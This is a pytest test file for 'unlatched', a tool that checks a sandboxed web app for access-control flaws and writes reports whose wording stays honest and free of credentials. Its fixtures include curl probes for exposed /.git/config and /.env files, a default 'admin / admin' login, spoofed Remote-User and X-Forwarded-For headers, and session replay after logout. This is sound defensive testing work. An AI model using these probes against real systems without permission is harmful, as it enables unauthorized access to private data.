"""The report must be clear, honest about what was skipped, and free of credentials."""

import contextlib
import json
import re
import shlex
import time
from collections import Counter
from dataclasses import replace
from urllib.parse import quote, quote_plus

import pytest

from unlatched.automatic import StrangerCheck
from unlatched.browser import UNCLEAR
from unlatched.classify import Result, Verdict
from unlatched.compare import Check, Comparison, OldFinding
from unlatched.compose import Change
from unlatched.record import Contacted
from unlatched.replay import (
    APP_REFUSES,
    APP_SILENT,
    COPY_THIS,
    LOGIN_ENDED,
    UNREADABLE,
    Believed,
    ListingCheck,
    LoggedOutCheck,
    LoginHeaderCheck,
    LogoutCheck,
    OtherAccountCheck,
    WellKnownCheck,
)
from unlatched.report import (
    _code,
    build_report,
    save_private,
    save_report,
    to_json,
    to_markdown,
    to_text,
)

URL = "http://127.0.0.1:4000"


def result(path, verdict, reason=""):
    return Result(path, verdict, reason, "account 1")


def report(results=(), listings=None, logout=None, **options):
    check = LoggedOutCheck(results=list(results), skipped=options.pop("skipped", Counter()))
    check.session_ended = options.pop("session_ended", False)
    return build_report(
        app="docker-compose.yml",
        url=URL,
        logged_out=check,
        listings=listings or ListingCheck(),
        logout=logout or LogoutCheck(tested=1),
        **{
            "changes": [],
            "opened_by": "the automatic browser",
            "canary_seen": True,
            "untested_ports": [],
            "well_known_only_ports": [],
            "stranger": StrangerCheck(tried=4, no_sign_up="found no sign-up page"),
            "others": OtherAccountCheck(not_tested="found no sign-up page"),
            "well_known": WellKnownCheck(asked=13),
            "login_headers": LoginHeaderCheck(tried=1),
            "contacted": Contacted(services={}, pages=[]),
            "images": [],
            "crashed": [],
            **options,
        },
    )


LEAK = result("/api/notes?page=1&x='", Verdict.CONFIRMED, "the answer contains unlatched-1")
CHECK = result("/settings", Verdict.REVIEW, "gives the same answer as with your login")
FINE = result("/me", Verdict.PROTECTED)


def test_the_command_follows_a_redirect_if_the_file_is_behind_it():
    behind = replace(result("/a/1", Verdict.CONFIRMED, "after a redirect"), redirected=True)
    assert f"\n  Try it: curl -L {URL}/a/1\n" in to_text(report([behind]))
    # Not the other findings, because there it would only show the login page.
    assert "-L" not in to_text(report([LEAK, CHECK]))
    # An app with an address of its own can send us to that one, and there it can be the live app.
    assert "-L" not in to_text(report([behind], own="localhost:3000"))
    part = replace(behind, path="http://localhost:8000/a/1")
    assert "-L" not in to_text(report([part]))


@pytest.mark.parametrize(
    ("path", "exact"),
    [
        ("/a?x=[1]", True),
        ("/[1-9]", True),
        ("/{a,b}", True),
        ("/a/../b", True),
        ("/a/./b", True),
        ("/a/..", True),
        ("/a/%2E%2e/b", True),
        # A normal command stays the same.
        ("/.git/config", False),
        ("/.env", False),
        ("/a/..b/.c.d", False),
        ("/a.b/c?d=1.2", False),
    ],
)
def test_curl_asks_for_exactly_this_address(path, exact):
    # Without these, `[1-9]` is nine addresses, and `/a/../b` is `/b`.
    [finding] = report([result(path, Verdict.CONFIRMED, "x")]).findings
    options = ["-g", "--path-as-is"] if exact else []
    assert shlex.split(finding.curl) == ["curl", *options, URL + path]


def test_confirmed_findings_come_first():
    text = to_text(report([CHECK, LEAK, FINE]))
    assert text.index("/api/notes") < text.index("/settings")
    assert "CONFIRMED" in text
    assert "/me" not in text


PICTURE = replace(result("/logo", Verdict.REVIEW, "gives the same answer"), picture=True)
WITHOUT = replace(result("/dashboard", Verdict.REVIEW, "gives the same answer"), without_text=True)


def why(*results, **options):
    [finding] = report(results, **options).findings
    return finding.why


def test_only_pictures_are_compared_with_a_logo():
    assert "such as a logo" in why(PICTURE)
    assert "Our test text was not in" in why(WITHOUT)
    for text in (why(WITHOUT), why(WITHOUT, PICTURE), why(CHECK)):
        assert "logo" not in text
        assert "decide whether everyone may see" in text
    # Only if we know it for all of them, and if it says something.
    unknown = replace(WITHOUT, path="/a", without_text=False)
    for text in (why(CHECK), why(WITHOUT, unknown), why(WITHOUT, canary_seen=False)):
        assert "test text" not in text


def test_an_open_picture_does_not_say_that_all_private_data_is_open():
    picture = replace(LEAK, path="/theme/logo", picture=True)
    assert "other private data" in why(LEAK)
    assert "other private data" in why(LEAK, picture)
    text = why(picture)
    assert "other private data" not in text
    assert "a picture with the text that we saved" in text and "other pictures" in text
    [finding] = report([picture]).findings
    assert finding.verdict == Verdict.CONFIRMED
    assert finding.title == "Anyone can read this without logging in"


def test_outside_findings_come_before_account_and_session_findings():
    built = report(
        [LEAK, FINE],
        listings=ListingCheck([result("/files/", Verdict.CONFIRMED, "contains unlatched-1.txt")]),
        logout=LogoutCheck(tested=1, still_open=["/notes"]),
        stranger=StrangerCheck(login="admin / admin", login_page="/login", tried=1),
        others=others(NOTE),
        well_known=well_known(("/.git/config", Verdict.CONFIRMED, "it is a git folder")),
        login_headers=LoginHeaderCheck(user=REMOTE_USER, tried=1),
    )
    checks = [finding.check for finding in built.findings]
    outside = {
        Check.LOGGED_OUT,
        Check.WELL_KNOWN,
        Check.LOGIN,
        Check.LOGIN_HEADER,
        Check.LISTING,
    }
    inside = {Check.OTHER_ACCOUNT, Check.LOGOUT}
    assert max(checks.index(c) for c in outside) < min(checks.index(c) for c in inside)
    text = " ".join(to_text(built).split())
    assert "7 confirmed findings and 0 to review" in text
    assert "3 requests we tested" in text


def test_pages_with_the_same_problem_are_one_finding():
    many = [
        result(f"/p{i}", Verdict.REVIEW, "gives the same answer as with your login")
        for i in range(30)
    ]
    built = report(many)
    assert len(built.findings) == 1
    text = to_text(built)
    assert "/p0" in text
    assert "20 more" in text
    # The saved report has all of them.
    assert "/p29" in to_markdown(built)


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_a_setup_code_is_never_in_the_report(write):
    code = "ab+c/d=="
    stranger = StrangerCheck(
        sign_up="yes", sign_up_page=f"/join/{code}", no_login=f"failed: {code}"
    )
    text = write(
        report(
            [
                result(f"/ready/{code}", Verdict.CONFIRMED, f"contains {code}"),
                result("/ready/ab%2Bc%2Fd%3D%3D/x", Verdict.REVIEW, "same"),
                result("/ready/ab%2Bc/d%3D%3D/y", Verdict.PROTECTED),
            ],
            logout=LogoutCheck(not_tested=f"no page {code}"),
            stranger=stranger,
            setup_code=code,
        )
    )
    assert "/ready/<setup-code>" in text
    assert "/join/<setup-code>" in text
    assert "ab+c" not in text
    assert "ab%2Bc" not in text


def test_the_same_page_with_other_values_is_shown_once():
    paths = ["/me.png?v=1", "/me.png?v=2", "/b", "/me.png?v=3&w=1"]
    built = report([result(path, Verdict.REVIEW, "same") for path in paths])
    text = to_text(built)
    assert "/me.png?v=1 (and 1 more with other values)" in text
    assert "/me.png?v=2" not in text
    assert "/me.png?v=3&w=1" in text
    assert "/me.png?v=2" in to_json(built)


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_finding_can_be_reproduced(write):
    text = write(report([LEAK]))
    assert "curl 'http://127.0.0.1:4000/api/notes?page=1&x='\"'\"''" in text
    assert "--keep" in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_keep_does_not_tell_the_user_to_pass_keep(write):
    text = write(report([LEAK], kept=True))
    assert "while the sandbox runs." in text
    assert "--keep" not in text
    # Without --keep, the report mentions it before the first command, not at the bottom.
    without = write(report([LEAK]))
    assert "Use --keep to leave it on." in without
    assert without.index("while the sandbox runs") < without.index("curl ")
    assert "while the sandbox runs" not in write(report([FINE], kept=True))
    # If every finding tells you to start the app yourself, the sandbox is not used at all.
    stranger = StrangerCheck(login="admin / admin", login_page="/login", tried=1)
    own_only = report([FINE], stranger=stranger, own="localhost:3000")
    assert "while the sandbox runs" not in write(own_only)
    assert "while the sandbox runs" in write(report([FINE], stranger=stranger))


def test_run_passes_keep_to_the_report(monkeypatch):
    from pathlib import Path
    from types import SimpleNamespace

    from conftest import FakePerson

    from unlatched import run, sandbox
    from unlatched.replay import TimeLimit

    monkeypatch.setattr(sandbox, "image_digest", lambda image: "sha256:1")
    monkeypatch.setattr(sandbox, "lookups_file", lambda run_id: None)
    monkeypatch.setattr(run, "load_lookups", lambda *_: {})
    monkeypatch.setattr(run, "check_logged_out", lambda *a, **k: LoggedOutCheck(results=[LEAK]))
    monkeypatch.setattr(run, "check_listings", lambda *a, **k: ListingCheck())
    monkeypatch.setattr(run, "check_well_known", lambda *a, **k: WellKnownCheck(asked=13))
    monkeypatch.setattr(run, "look_again", lambda *a, **k: None)
    monkeypatch.setattr(run, "check_after_logout", lambda *a, **k: LogoutCheck(tested=1))
    monkeypatch.setattr(run, "check_login_headers", lambda *a, **k: LoginHeaderCheck(tried=1))
    monkeypatch.setattr(run, "check_still_there", lambda *a, **k: None)
    monkeypatch.setattr(run, "check_not_banned", lambda *a, **k: None)
    monkeypatch.setattr(run._Test, "explain_crashes", lambda self: [])

    for keep in (True, False):
        person = FakePerson(interactive=False)
        parts = SimpleNamespace(
            replayer=SimpleNamespace(limit=TimeLimit(), check_proxy=lambda: None),
            own=None,
            others={},
            https=set,
            not_used=lambda *_: ([], []),
        )
        visitor = SimpleNamespace(
            name="the automatic browser",
            setup_code=SimpleNamespace(code=""),
            second_account=lambda: StrangerCheck(tried=4, no_sign_up="found no sign-up page"),
            log_out=lambda: None,
            come_back_as_a_stranger=lambda so_far: so_far,
            names=(),
            contacted=[],
            more_contacted=False,
            pages_left=False,
            uploads_failed=False,
            used="",
            open_app=None,
            not_loaded=set(),
            not_reached=set(),
            own=None,
        )
        test = run._Test(
            *(
                person,
                "0123456789ab",
                4000,
                "unlatched-1",
                run.Options(keep=keep),
                [],
                [],
                {},
                parts,
            ),
        )
        test.recording = SimpleNamespace(
            split=lambda: {}, current=lambda: [], start=lambda *_: None
        )
        test.get_in = lambda stack, visitor=visitor: visitor
        built = test.run(Path("a.yml"), SimpleNamespace(changes=[]), 0.0)
        assert built.kept is keep
        assert ("--keep" in person.screen) is (not keep)


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_nothing_found_never_sounds_like_a_guarantee(write):
    text = " ".join(write(report([FINE, result("/", Verdict.PUBLIC)])).split())
    assert "Nothing found in the 2 requests we tested" in text
    assert "That does not mean there are no bugs" in text
    assert "safe" not in text.lower()
    assert "secure" not in text.lower()
    # Not shown when there is a finding or when nothing was tested.
    assert "does not mean there are no bugs" not in " ".join(write(report([LEAK])).split())
    assert "does not mean there are no bugs" not in " ".join(write(report([])).split())


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_testing_nothing_is_not_a_result(write):
    built = report([result("/gone", Verdict.SKIPPED, "did not work with your login either")])
    text = write(built)
    assert "Nothing was tested" in text
    assert "Nothing found" not in text
    assert built.tested == 0


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_seeing_only_the_start_page_is_not_a_result(write):
    start = result("/", Verdict.PROTECTED)
    files = [result(f"/{i}.js", Verdict.SHIPPED) for i in range(20)]
    login = result("/login", Verdict.PUBLIC)
    built = report([start, *files, login])
    assert built.too_little
    text = write(built)
    assert "Too little was tested" in text
    assert "--manual" in text
    assert "Nothing found" not in text
    # One private page is enough. Some apps have all of their pages on one address.
    for path in ("/me", "/?page=notes", "http://localhost:8000/notes"):
        assert not report([start, *files, result(path, Verdict.PROTECTED)]).too_little
    # Someone who already used --manual is not told to try --manual.
    manual = report([start], opened_by="you, in your own browser")
    assert "--manual" not in write(manual)


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_a_part_that_stopped_is_not_a_clean_result(write):
    # Such as a database without a password. The app then often still shows a login page.
    text = " ".join(write(report([FINE], crashed=["db", "worker"])).split())
    assert "Nothing found" not in text
    assert "A part of the app stopped with an error, so this says nothing about the app" in text
    assert "db" in text
    assert "worker" in text


def test_a_finding_is_not_hidden_if_a_part_stopped():
    text = " ".join(to_text(report([LEAK], crashed=["db"])).split())
    assert "Result: 1 confirmed" in text
    assert "Careful: db stopped with an error" in text


def test_a_finding_is_not_hidden_if_little_was_tested():
    well_known = WellKnownCheck(asked=13, results=[result("/metrics", Verdict.REVIEW)])
    text = to_text(report([result("/", Verdict.PROTECTED)], well_known=well_known))
    assert "0 confirmed findings and 1 to review" in text
    assert "nothing behind the start page" in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_what_was_skipped_is_always_shown(write):
    text = write(
        report(
            [result("/gone", Verdict.SKIPPED, "did not work with your login either"), FINE]
            + [result(f"/{i}.css", Verdict.SHIPPED) for i in range(3)],
            skipped=Counter({"can change something": 4}),
            logout=LogoutCheck(not_tested="no logout request was recorded"),
            session_ended=True,
        )
    )
    assert "4 can change something" in text
    assert "1 did not work with your login either" in text
    assert "3 came with the app" in text
    assert "not tested: no logout request was recorded" in text
    assert "session ended" in text


def test_sessions_after_logout_are_one_finding_without_credentials():
    logout = LogoutCheck(tested=2, still_open=["/a", "/b"], token_expires=1800000000)
    built = report(logout=logout)
    [finding] = built.findings
    assert finding.verdict == Verdict.CONFIRMED
    text = to_text(built)
    assert "<your-session-cookie>" in text
    assert "2027-01-15" in text


def test_a_token_that_ends_soon_says_how_soon():
    logout = LogoutCheck(tested=1, still_open=["/a"], token_expires=time.time() + 15 * 60 + 5)
    assert "the token expires in 15 minutes" in " ".join(
        to_text(report([FINE], logout=logout)).split()
    )


def test_the_command_uses_the_kind_of_login_the_app_uses():
    logout = LogoutCheck(tested=1, still_open=["/a"], credential="Authorization")
    text = to_text(report([FINE], logout=logout))
    assert "-H 'Authorization: <your-login-token>'" in text
    assert "Cookie" not in text


@pytest.mark.parametrize(
    "path",
    [
        "/feed/34b39f544476447f61b9419a0d91ae9cbd04f835/all",
        "/file/0b9f3c52-7c1e-4a53-9d5e-3f1f6f0f9a11.png",
        "/s/aB3dE5fG7hJ9kL1mN3pQ",
    ],
)
def test_a_secret_link_is_not_called_open_to_anyone(path):
    found = report([result(path, Verdict.CONFIRMED, "the answer contains unlatched-1"), LEAK])
    assert [f.title for f in found.findings] == [
        "Anyone with the link can read this without logging in",
        "Anyone can read this without logging in",
    ]
    assert found.confirmed


@pytest.mark.parametrize("path", ["/files/12", "/a-very-long-title-of-an-article-from-2024"])
def test_an_address_that_can_be_guessed_is_open_to_anyone(path):
    [finding] = report([result(path, Verdict.CONFIRMED, "the answer contains it")]).findings
    assert finding.title == "Anyone can read this without logging in"


def test_an_app_that_was_mostly_skipped_is_not_a_clean_result():
    for much in ({"can change something": 30}, {"live connection (WebSocket)": 30}):
        assert "only tested a small part" in to_text(report([FINE], skipped=Counter(much)))
    assert "small part" not in to_text(report([FINE, CHECK], skipped=Counter({"other": 30})))


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_command_has_all_headers_that_the_page_needs(write):
    needs = (("X-Csrf-Token", COPY_THIS), ("X-Requested-With", "fetch"))
    logout = LogoutCheck(tested=1, still_open=["/me"], needs=needs)
    text = write(report([], logout=logout))
    headers = f"-H 'X-Csrf-Token: {COPY_THIS}' -H 'X-Requested-With: fetch'"
    assert f"curl {URL}/me {headers} -H 'Cookie: <your-session-cookie>'" in text
    assert "before you log out" in " ".join(text.split())

    page = replace(result("/notes/7", Verdict.CONFIRMED, "it can"), needs=needs)
    text = write(report([], others=OtherAccountCheck(results=[page], tested=1)))
    cookie = "-H 'Cookie: <session-cookie-of-another-account>'"
    assert f"curl {URL}/notes/7 {headers} {cookie}" in text
    assert "with the other account" in " ".join(text.split())
    # Not every request of an app has them.
    assert "a request that has all these headers" in " ".join(text.split())


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_command_says_it_if_there_is_more_than_one_cookie_to_copy(write):
    logout = LogoutCheck(tested=1, still_open=["/me"], more_cookies=True)
    text = " ".join(write(report([], logout=logout)).split())
    assert f"curl {URL}/me -H 'Cookie: <your-session-cookie>'" in text
    assert "more than one cookie" in text and "before you log out" in text
    # With other headers, there is one explanation for all of them.
    logout = replace(logout, needs=(("X-Csrf-Token", COPY_THIS),))
    text = " ".join(write(report([], logout=logout)).split())
    assert text.count("before you log out") == 1 and "all these headers" in text


@pytest.mark.parametrize("write", [to_markdown, to_json])
def test_what_the_browser_did_is_in_the_saved_report(write):
    used = "opened 3 pages, sent 1 form, uploaded 0 files"
    assert used in write(report([FINE], used=used))
    # On the screen, it is there already.
    assert used not in to_text(report([FINE], used=used))
    # With --manual, we don't know this.
    assert "In the app:" not in to_markdown(report([FINE]))


def test_the_headers_of_a_command_do_not_split_a_finding():
    # Only the first address of a finding is in its command, so only that one has them.
    needs = (("X-Csrf-Token", COPY_THIS),)
    first = replace(result("/notes/7", Verdict.CONFIRMED, "it can"), needs=needs)
    code = "0123456789abcdef0123456789abcdef"
    pages = [first, *(replace(first, path=p, needs=()) for p in ("/notes/8", f"/share/{code}"))]
    guessed, secret = report([], others=OtherAccountCheck(results=pages, tested=3)).findings
    assert guessed.paths == ["/notes/7", "/notes/8"]
    assert COPY_THIS in guessed.curl
    assert secret.paths == [f"/share/{code}"]
    assert COPY_THIS not in secret.curl
    # Without a login, pages that need another header are another finding, as before.
    assert len(report([replace(page, reason="open") for page in pages[:2]]).findings) == 2


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_command_without_other_headers_needs_no_explanation(write):
    text = write(report([], logout=LogoutCheck(tested=1, still_open=["/me"])))
    assert "Network" not in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_page_that_is_the_same_for_everyone_is_not_a_private_page(write):
    frame = replace(FINE, for_everyone=True)
    live = Counter({"live connection (WebSocket)": 1})

    def text(*results):
        return " ".join(write(report(results, skipped=live)).split())

    assert "only tested a small part" in text(*[frame] * 16)
    assert "16 protected (16 the same for everyone)" in text(*[frame] * 16)
    assert "only tested a small part" in text(*[frame] * 16, FINE, FINE)
    # With enough private pages, the frame around them changes nothing.
    enough = text(*[frame] * 16, FINE, FINE, FINE)
    assert "small part" not in enough
    assert "19 protected (16 the same for everyone)" in enough
    assert "3 protected" in text(FINE, FINE, FINE) and "for everyone" not in text(FINE, FINE, FINE)


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_only_pages_that_are_the_same_for_everyone_is_not_a_clean_result(write):
    frame = replace(FINE, for_everyone=True)
    public = result("/login", Verdict.PUBLIC)
    built = report([frame] * 16 + [public])
    assert built.incomplete and not built.found
    text = " ".join(write(built).split())
    assert "Nothing private was tested" in text
    assert "the same with and without a login" in text
    assert "Nothing found" not in text
    # One page that changes with a login is enough.
    for private in (FINE, CHECK, LEAK):
        assert not report([frame] * 16 + [private]).incomplete
    assert "Nothing private" not in write(report([frame, FINE]))
    # Without such a page, everything stays as it was.
    assert not report([FINE]).incomplete


def test_a_finding_is_not_hidden_if_nothing_private_was_tested():
    well_known = WellKnownCheck(asked=13, results=[result("/metrics", Verdict.REVIEW)])
    built = report([replace(FINE, for_everyone=True)], well_known=well_known)
    assert built.found
    text = " ".join(to_text(built).split())
    assert "0 confirmed findings and 1 to review" in text
    assert "Careful: every protected page is the same with and without a login" in text
    assert "--manual" in text
    manual = report([replace(FINE, for_everyone=True)], opened_by="you, in your own browser")
    assert "--manual" not in to_text(manual)


def test_the_json_says_how_many_pages_are_the_same_for_everyone():
    data = json.loads(to_json(report([replace(FINE, for_everyone=True), FINE])))
    assert data["same_for_everyone"] == 1
    # They are still closed for a comparison with a later run.
    assert data["verdicts"] == {"protected": 2}
    assert data["format"] == 2


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_an_app_that_uses_websockets_for_most_things_gets_a_warning(write):
    ws = lambda n: Counter({"live connection (WebSocket)": n})  # noqa: E731
    # 2 private pages next to a WebSocket, or 1 private page in a static-heavy SPA.
    assert "only tested a small part" in " ".join(write(report([FINE] * 2, skipped=ws(4))).split())
    shipped = [result(f"/{i}.js", Verdict.SHIPPED) for i in range(10)]
    assert "only tested a small part" in " ".join(
        write(report([FINE, *shipped], skipped=ws(1))).split()
    )
    # A normal app that merely has a live-update WebSocket or Socket.IO polling next to many tested
    # private pages does not warn, even if polling produced many live requests.
    assert "small part" not in write(report([FINE] * 3, skipped=ws(1)))
    public = [result(f"/{i}", Verdict.PUBLIC) for i in range(30)]
    assert "small part" not in write(report([FINE] * 4 + public, skipped=ws(1)))
    # One live request next to 32 pages is a reason to warn, but not what the app "mostly" uses.
    text = " ".join(write(report([FINE] * 2 + public, skipped=ws(1))).split())
    assert "only tested a small part" in text
    assert "mostly" not in text
    assert "small part" not in write(report([FINE] * 20 + shipped, skipped=ws(25)))
    # Writing requests below tested count (like leaky, tight, or a normal SPA) still do not warn.
    assert "small part" not in write(
        report([FINE] * 3, skipped=Counter({"can change something": 2}))
    )
    assert "small part" not in write(report([]))


@pytest.mark.parametrize(("tested", "words"), [(1, "(1 page tested)"), (2, "(2 pages tested)")])
def test_one_page_is_not_called_pages(tested, words):
    assert words in report([FINE], logout=LogoutCheck(tested=tested)).logout


def test_confirmed_findings_are_reported_privately():
    assert "privately" in to_text(report([LEAK]))
    assert "privately" not in to_text(report([CHECK]))


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_people_first_check_if_it_is_meant_to_be_open(write):
    # Without this, makers get reports about pages that are public on purpose.
    text = " ".join(write(report([LEAK])).split())
    assert text.index("not that it is a mistake") < text.index("privately")
    assert "settings and the documentation" in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_well_known_login_is_confirmed_and_says_how_to_try_it(write):
    stranger = StrangerCheck(login="admin / admin", login_page="/login", tried=1)
    built = report([FINE], stranger=stranger)
    [finding] = built.findings
    assert finding.verdict == Verdict.CONFIRMED
    text = write(built)
    assert "admin / admin" in text
    # A form can't be sent with one curl command, so this one is for the browser.
    assert f"open {URL}/login in a private window" in " ".join(text.split())
    assert "curl" not in text


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_an_app_with_its_own_address_can_be_checked_too(write):
    stranger = StrangerCheck(login="admin / admin", login_page="/login", tried=1)
    logout = LogoutCheck(tested=1, still_open=["/me"])
    text = write(report([LEAK], stranger=stranger, logout=logout, own="localhost:3000"))
    text = " ".join(text.split())
    assert f"curl {URL}/me -H 'Host: localhost:3000' -H 'Cookie: <your-session-cookie>'" in text
    # In someone's own browser, the sandbox can't be on that address.
    assert "start the app yourself, open http://localhost:3000/login in a private window" in text


def test_a_finding_in_another_part_of_the_app_can_be_reproduced():
    leak = result("http://localhost:8000/notes/7", Verdict.CONFIRMED, "the answer contains it")
    metrics = Result("http://localhost:8000/metrics", Verdict.REVIEW, "numbers", None)
    stranger = StrangerCheck(sign_up="yes", sign_up_page="http://localhost:8000/signup")
    found = WellKnownCheck(results=[metrics], asked=26)
    built = report([leak], own="localhost:3000", well_known=found, stranger=stranger)
    text = " ".join(to_text(built).split())
    assert "http://localhost:8000/notes/7 Try it" in text
    assert f"curl {URL}/notes/7 -H 'Host: localhost:8000'" in text
    assert f"curl {URL}/metrics -H 'Host: localhost:8000'" in text
    assert "open http://localhost:8000/signup in a private window" in text
    # Also if the page itself works on our address.
    text = " ".join(to_text(report([], stranger=stranger)).split())
    assert "start the app yourself, open http://localhost:8000/signup in a private" in text


@pytest.mark.parametrize("write", [to_text, to_markdown, to_json])
def test_the_sign_up_address_has_no_credentials(write):
    stranger = StrangerCheck(sign_up="yes", sign_up_page="/signup?token=abc123&lang=en")
    text = write(report([FINE], stranger=stranger))
    assert "/signup?lang=en" in text
    assert "abc123" not in text


def test_a_finding_is_never_hidden_because_no_page_could_be_tested():
    text = to_text(report(stranger=StrangerCheck(login="admin / admin")))
    assert "1 confirmed" in text
    assert "Nothing was tested" not in text


def test_open_sign_up_is_for_the_user_to_decide():
    # Many apps are meant to have it, so this is never confirmed and never a report to the makers.
    stranger = StrangerCheck(sign_up="a second visitor could create an account")
    built = report([FINE], stranger=stranger)
    [finding] = built.findings
    assert finding.verdict == Verdict.REVIEW
    assert "a second visitor could create an account" in to_text(built)
    assert "privately" not in to_text(built)


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_what_a_stranger_could_not_do_is_shown_too(write):
    refused = StrangerCheck(tried=4, no_sign_up="could not create a second account")
    text = " ".join(write(report([FINE], stranger=refused)).split())
    assert "none of the 4 we tried works" in text
    assert "could not create a second account" in text
    one = " ".join(write(report([FINE], stranger=replace(refused, tried=1))).split())
    assert "Well-known logins: the only one that we could try does not work" in one
    nothing = StrangerCheck(no_login="not tested: x", no_sign_up="not tested: y")
    text = " ".join(write(report([FINE], stranger=nothing)).split())
    assert "Well-known logins: not tested: x" in text
    assert "Sign-up as a stranger: not tested: y" in text


def others(*results, **fields):
    return OtherAccountCheck(results=list(results), tested=3, **fields)


NOTE = result("/notes/7", Verdict.CONFIRMED, "the second account can read unlatched-1")


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_page_that_other_accounts_can_open_can_be_reproduced(write):
    built = report([FINE], others=others(NOTE))
    [finding] = built.findings
    assert finding.verdict == Verdict.CONFIRMED
    assert finding.title == "Other accounts can open your private pages"
    text = write(built)
    assert f"curl {URL}/notes/7 -H 'Cookie: <session-cookie-of-another-account>'" in text
    assert "could open 1 of the 3 private pages" in " ".join(text.split())
    # The page was already counted when we asked for it without a login.
    assert built.tested == 1


def test_the_command_for_another_account_uses_the_kind_of_login_the_app_uses():
    text = to_text(report([FINE], others=others(NOTE, credential="Authorization")))
    assert "-H 'Authorization: <login-token-of-another-account>'" in text


def test_a_secret_link_is_not_called_open_to_every_account():
    path = "/notes/0b9f3c52-7c1e-4a53-9d5e-3f1f6f0f9a11"
    built = report([FINE], others=others(result(path, Verdict.CONFIRMED, "x")))
    [finding] = built.findings
    assert finding.title == "Other accounts with the link can open your private pages"
    assert finding.verdict == Verdict.CONFIRMED


CODE = "0b9f3c52-7c1e-4a53-9d5e-3f1f6f0f9a11"


@pytest.mark.parametrize("path", ["/pictures/7", f"/pictures/{CODE}"])
@pytest.mark.parametrize("other_account", [False, True])
def test_a_picture_behind_a_link_can_be_meant_for_others(path, other_account):
    def finding(*pages):
        if other_account:
            return report([FINE], others=others(*pages)).findings[0]
        return report(pages).findings[0]

    picture = replace(NOTE, path=path, picture=True)
    page = replace(NOTE, path=path.replace("pictures", "notes"))
    assert "profile picture" in finding(picture).why
    # Only the text is different. And one page that is no picture is enough for the normal text.
    assert finding(picture).title == finding(page).title
    assert finding(picture).verdict == Verdict.CONFIRMED
    for pages in ([page], [picture, page]):
        assert "picture" not in finding(*pages).why


def test_sharing_on_purpose_is_one_finding_to_review():
    pages = [result(f"/notes/{n}", Verdict.REVIEW, "came across it") for n in range(3)]
    [finding] = report([FINE], others=others(*pages)).findings
    assert finding.verdict == Verdict.REVIEW
    assert finding.title == "Every account can see what the others make"
    assert "privately" not in to_text(report([FINE], others=others(*pages)))


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_an_app_that_speaks_https_is_explained(write):
    # Otherwise it is strange that the commands start with http://.
    line = "The app speaks HTTPS itself"
    built = report([LEAK], https=["127.0.0.1:4000"])
    assert line in " ".join(write(built).split())
    assert f"curl '{URL}/" in write(built)
    assert json.loads(to_json(built))["https"] is True
    # Another part can speak HTTPS too, but then the one that we opened doesn't.
    built = report([LEAK], https=["localhost:8443"])
    assert line not in " ".join(write(built).split())
    assert json.loads(to_json(built))["https"] is False


def test_the_address_for_a_browser_has_https_if_the_app_needs_it():
    stranger = StrangerCheck(login="admin / admin", login_page="/login")
    built = report([FINE], stranger=stranger, own="localhost:8443", https=["localhost:8443"])
    assert "open https://localhost:8443/login in" in built.findings[0].steps
    built = report([FINE], stranger=stranger, own="localhost:8443")
    assert "open http://localhost:8443/login in" in built.findings[0].steps


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_page_that_did_not_load_completely_is_not_a_clean_result(write):
    addresses = [f"https://127.0.0.1:4000/{name}.js" for name in "abcde"]
    built = report([FINE], not_loaded=addresses)
    text = " ".join(write(built).split())
    assert "the test is not complete" in text
    assert "/c.js and 2 more, and https:// does not work in the sandbox" in text
    assert json.loads(to_json(built))["not_loaded"] == addresses
    # A finding is still a finding.
    assert "1 confirmed" in write(report([LEAK], not_loaded=addresses))
    assert "not complete" not in write(report([FINE]))


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_what_another_account_could_not_do_is_shown_too(write):
    text = " ".join(write(report([FINE], others=others())).split())
    assert "Second account: could not open any of the 3 private pages" in text
    text = " ".join(write(report([FINE])).split())
    assert "Second account: not tested: found no sign-up page" in text


def well_known(*pages, closed=()):
    found = [Result(*page, account=None) for page in pages]
    return WellKnownCheck(found, asked=13, closed=list(closed))


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_open_well_known_addresses_say_why_that_matters(write):
    git = "it is a git folder"
    pages = [
        ("/.git/config", Verdict.CONFIRMED, git),
        ("/.git/HEAD", Verdict.CONFIRMED, git),
        ("/metrics", Verdict.REVIEW, "numbers"),
        ("/actuator", Verdict.REVIEW, "links"),
        ("/openapi.json", Verdict.REVIEW, "a description"),
    ]
    built = report([FINE], well_known=well_known(*pages))
    assert [(f.title, f.paths) for f in built.findings] == [
        ("Anyone can read the source code or settings", ["/.git/config", "/.git/HEAD"]),
        ("Anyone can see numbers about the server", ["/metrics"]),
        ("Anyone can look inside the app", ["/actuator"]),
        ("Anyone can read the description of the API", ["/openapi.json"]),
    ]
    text = write(built)
    assert f"curl {URL}/.git/config" in text
    assert "Well-known addresses: 5 of the 13 are open" in " ".join(text.split())


REMOTE_USER = Believed([("Remote-User", "o'neil")], ["/notes/1", "/notes/2"])
FROM_HERE = Believed([("X-Forwarded-For", "127.0.0.1")], ["/notes/1"])


@pytest.mark.parametrize("write", [to_text, to_markdown])
def test_a_header_that_says_who_you_are_is_one_finding(write):
    built = report([FINE], login_headers=LoginHeaderCheck(user=REMOTE_USER, tried=2))
    [finding] = built.findings
    assert finding.verdict == Verdict.CONFIRMED
    assert finding.title == "Anyone can say that they are you"
    assert finding.paths == ["/notes/1", "/notes/2"]
    # The name can come from the app, so it must not end the quotes.
